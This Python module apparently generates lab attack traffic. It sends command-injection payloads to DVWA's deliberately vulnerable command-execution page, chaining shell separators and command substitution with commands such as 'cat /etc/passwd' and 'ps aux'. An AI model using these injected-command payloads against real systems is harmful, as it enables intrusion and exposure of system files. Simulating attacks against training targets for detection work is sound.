"""Command injection against DVWA's command-execution page: one POST with an injected shell separator per step."""
from bots.common import http

ATTACK_TYPE = "cmdi"
DEFAULT_RATE = 1.0
TARGET_KEYS = ("dvwa",)
EVENTS_PER_ACTION = 1.0

SEPARATORS = [";", "; ", "|", " | ", " && ", "||", " & ", "\n"]
# Read-only commands only.
COMMANDS = ["id", "whoami", "uname -a", "ls -la", "pwd", "cat /etc/passwd", "cat /etc/hosts", "ps aux"]


def step(ctx):
    rng = ctx.rng
    host = rng.choice(["127.0.0.1", "localhost", f"192.168.1.{rng.randint(1, 254)}", ""])
    command = rng.choice(COMMANDS)
    payload = rng.choice([host + rng.choice(SEPARATORS) + command, f"{host}$({command})", f"{host};`{command}`"])
    http(ctx, "POST", f"{ctx.targets['dvwa']}/vulnerabilities/exec/",
         data={"ip": payload, "Submit": "Submit"}, cookies={"security": "low"})
